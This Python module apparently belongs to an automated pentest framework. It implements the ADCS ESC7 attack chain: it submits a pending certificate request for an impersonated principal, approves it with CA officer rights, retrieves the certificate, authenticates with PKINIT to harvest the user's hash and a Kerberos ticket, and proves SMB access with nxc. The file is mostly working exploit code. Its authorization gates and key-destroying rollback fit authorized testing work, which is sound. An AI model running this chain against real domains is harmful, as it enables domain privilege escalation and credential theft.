"""ESC7 ManageCertificates: approve a pending request, then prove certificate use.

The pending key and retrieved certificate live in a fresh per-run directory.
This avoids Certipy loading an unrelated ``<request-id>.key`` from a prior run.
No CA ACL or template setting is changed by this route. Issued CA database
records remain an operator follow-up; all local bearer material is removed.
"""

from __future__ import annotations

import re
import tempfile
from pathlib import Path

from .. import netresolve, proof
from ..recommend import values
from ._adcs_request_common import ADCSRequestExecutor
from ._reveal_common import pkinit_hashes
from ._rollback_common import key_material_obligation, key_material_paths
from .adcs_esc1 import _RE_REQUEST_ID, _RE_AUTH_OK, _RE_NXC_PWNED, _RE_NXC_AUTH_OK
from .base import StepRecord, redact_argv


_RE_PENDING = re.compile(
    r"(pending approval|Got error while requesting certificate|"
    r"request.*denied|taken under submission)",
    re.I,
)
_RE_ISSUED = re.compile(r"Successfully issued certificate request ID\s+(\d+)", re.I)
_RE_KEY_SAVED = re.compile(r"Wrote private key to ['\"]?([^'\"\s]+\.key)", re.I)
_RE_KEY_LOADED = re.compile(r"Loaded private key from ['\"]?([^'\"\s]+\.key)", re.I)
_RE_PFX_SAVED = re.compile(r"Wrote certificate and private key to ['\"]?([^'\"\s]+\.pfx)", re.I)


class ADCSESC7PendingExecutor(ADCSRequestExecutor):
    """A CA officer approves one request and authenticates with its certificate."""

    technique = "ADCS-ESC7-PENDING"
    verified_recipe = True
    template_default = "SubCA"
    template_description = (
        "Template for a pending or denied request that the "
        "CA officer can approve; override from the finding."
    )
    recipe_ref = (
        "Certipy 5.1 pending request: req -template <T> -upn <principal> "
        "-> <id>.key; ca -issue-request <id>; req -retrieve <id> "
        "-> PFX; auth -> ticket; nxc SMB ticket proof; destroy key material"
    )

    def steps_preview(self, ctx, finding, params):
        v = values(params)
        return [
            f"certipy-ad req -ca {v['ca']} -template {v['template']} "
            f"-upn {self._upn(v['impersonate'], ctx.config.domain)} "
            f"-target {v['ca_host']} (save pending key)",
            f"certipy-ad ca -ca {v['ca']} -issue-request <returned-id> "
            f"-target {v['ca_host']} (ManageCertificates approval)",
            f"certipy-ad req -ca {v['ca']} -retrieve <returned-id> "
            f"-target {v['ca_host']} (load matching private key)",
            f"certipy-ad auth -pfx *** -dc-ip {ctx.config.dc_ip} (PKINIT)",
            f"nxc smb {v['target_host']} --use-kcache (ticket-backed proof)",
            "ROLLBACK: destroy the per-run .key/.pfx/.ccache and verify absence",
        ]

    def execute(self, ctx, finding, params):
        artifact = {"_reveal": []}
        ctx._pending_reveal_artifact = artifact
        cfg, v = ctx.config, values(params)
        root = Path(ctx.output_dir).resolve()
        root.mkdir(parents=True, exist_ok=True)
        run_dir = Path(tempfile.mkdtemp(prefix="esc7-pending-", dir=root))
        steps, errors = [], []
        gate = {"classifier": "not_required", "op": None}
        mutation = {
            "applied": False,
            "rollback": {"performed": False, "method": None, "verified": False},
        }

        def finish(terminal=None, complete=False):
            artifact.update(self._artifact(steps, gate, mutation, terminal, complete, errors))
            return artifact

        def record(name, argv, res, ok):
            steps.append(
                StepRecord(
                    name=name, ok=ok, argv_display=redact_argv(argv), returncode=res.returncode
                )
            )

        upn = self._upn(v["impersonate"], cfg.domain)
        for op in ("adcs_cert_request", "adcs_ca_issue_request"):
            verdict = ctx.authorizer.authorize(
                op, {"ca": v["ca"], "template": v["template"], "upn": upn}
            )
            if verdict == "denied":
                gate.update(classifier="denied", op=op)
                errors.append(f"gate_denied:{op}")
                run_dir.rmdir()
                return finish()
            if verdict == "approved":
                gate.update(classifier="approved", op=op)

        auth = self._op_auth_argv(cfg)
        common = [*auth, "-dc-ip", cfg.dc_ip, "-ca", v["ca"], "-target", v["ca_host"]]
        # A caller may have registered a CA-role rollback before entering this
        # request path. Keep that obligation alongside the key snapshot.
        ctx._pending_teardown = {
            **(ctx._pending_teardown or {}),
            **key_material_obligation(run_dir, ca=v["ca"], run_dir=str(run_dir)),
        }
        mutation["applied"] = True  # a request may be entered in the CA database
        argv = ["certipy-ad", "req", *common, "-template", v["template"], "-upn", upn]
        if v.get("ldap_scheme"):
            argv += ["-ldap-scheme", v["ldap_scheme"]]
        res = ctx.runner.run(argv, timeout=cfg.tool_timeout_s, cwd=str(run_dir), input_data="y\n")
        output = (res.stdout or "") + (res.stderr or "")
        request_match = _RE_REQUEST_ID.search(output)
        key_match = _RE_KEY_SAVED.search(output)
        request_id = request_match.group(1) if request_match else None
        key = run_dir / f"{request_id}.key" if request_id else None
        request_ok = bool(
            request_id
            and key_match
            and _RE_PENDING.search(output)
            and key_match.group(1) == f"{request_id}.key"
            and key.is_file()
        )
        record("pending_request", argv, res, request_ok)
        if not request_ok:
            errors.append("pending_request_unconfirmed")
            return finish()

        argv = ["certipy-ad", "ca", *common, "-issue-request", request_id]
        res = ctx.runner.run(argv, timeout=cfg.tool_timeout_s, cwd=str(run_dir))
        output = (res.stdout or "") + (res.stderr or "")
        issued = _RE_ISSUED.search(output)
        issue_ok = bool(res.returncode == 0 and issued and issued.group(1) == request_id)
        record("issue_request", argv, res, issue_ok)
        if not issue_ok:
            errors.append("issue_request_failed")
            return finish()

        argv = ["certipy-ad", "req", *common, "-retrieve", request_id]
        res = ctx.runner.run(argv, timeout=cfg.tool_timeout_s, cwd=str(run_dir))
        output = (res.stdout or "") + (res.stderr or "")
        loaded, saved = _RE_KEY_LOADED.search(output), _RE_PFX_SAVED.search(output)
        pfx = self._parse_pfx(output, run_dir, v["impersonate"])
        retrieve_ok = bool(
            res.returncode == 0
            and loaded
            and saved
            and loaded.group(1) == f"{request_id}.key"
            and Path(pfx).is_file()
        )
        record("retrieve_certificate", argv, res, retrieve_ok)
        if not retrieve_ok:
            errors.append("retrieve_certificate_failed")
            return finish()

        argv = ["certipy-ad", "auth", "-pfx", pfx, "-dc-ip", cfg.dc_ip]
        res = ctx.runner.run(argv, timeout=cfg.tool_timeout_s, cwd=str(run_dir))
        output = (res.stdout or "") + (res.stderr or "")
        mapped_identity = re.search(rf"Got hash for ['\"]?{re.escape(upn)}['\"]?\s*:", output, re.I)
        auth_ok = res.returncode == 0 and bool(_RE_AUTH_OK.search(output)) and bool(mapped_identity)
        ccache = self._parse_ccache(output, run_dir)
        record("cert_auth", argv, res, auth_ok)
        if auth_ok:
            artifact["_reveal"].extend(pkinit_hashes(self.technique, v["impersonate"], output))
        else:
            errors.append("cert_auth_failed")

        access_ok = False
        if auth_ok and ccache and Path(ccache).is_file():
            argv = [
                "nxc",
                "smb",
                v["target_host"],
                "--use-kcache",
                *netresolve.nxc_kerberos_flags(cfg),
            ]
            res = ctx.runner.run(
                argv, timeout=cfg.tool_timeout_s, cwd=str(run_dir), env={"KRB5CCNAME": ccache}
            )
            access_ok = res.returncode == 0 and bool(
                _RE_NXC_PWNED.search(res.stdout or "") or _RE_NXC_AUTH_OK.search(res.stdout or "")
            )
            record("nxc_access", argv, res, access_ok)
        if not access_ok:
            errors.append("nxc_access_failed")

        terminal = proof.build_terminal_fact(
            self.terminal_kind,
            ok=bool(request_ok and issue_ok and retrieve_ok and auth_ok and access_ok),
            impersonated=v["impersonate"],
            predicate=(
                f"approved request {request_id} on {v['ca']}, retrieved its "
                f"certificate for {upn}, used PKINIT and gained "
                f"ticket-backed access to {v['target_host']}"
            ),
            proof_token=proof.proof_token(
                self.technique, cfg.domain, v["ca"], request_id, upn, "cert_pkinit"
            ),
            extra={
                "ca": v["ca"],
                "template": v["template"],
                "ca_host": v["ca_host"],
                "request_id": request_id,
            },
        )
        self._rollback(ctx, mutation, steps, errors)
        errors.append(f"advisory:rotate_credentials:{upn}")
        errors.append(f"advisory:ca_db_revocation_followup:request_id={request_id}")
        return finish(terminal, bool(access_ok and mutation["rollback"]["verified"]))

    def teardown(self, ctx, obligation):
        if ctx.authorizer.authorize("rollback", {"ca": obligation.get("ca")}) == "denied":
            return {"performed": False, "verified": False, "method": None}
        verified = self._clean(obligation, [])
        return {
            "performed": True,
            "verified": verified,
            "method": "destroy pending key, certificate, and ticket",
        }

    def _rollback(self, ctx, mutation, steps, errors):
        obligation = ctx._pending_teardown
        if ctx.authorizer.authorize("rollback", {"ca": obligation.get("ca")}) == "denied":
            errors.append("gate_denied:rollback")
            return
        rollback = mutation["rollback"]
        rollback.update(performed=True, method="destroy pending key, certificate, and ticket")
        rollback["verified"] = self._clean(obligation, steps)
        if not rollback["verified"]:
            errors.append("rollback_unverified")

    def _clean(self, obligation, steps):
        paths = key_material_paths(obligation)
        removed = self._destroy_key_material(paths, steps)
        run_dir = Path(obligation["run_dir"])
        try:
            run_dir.rmdir()
        except OSError:
            pass
        return removed and not run_dir.exists()
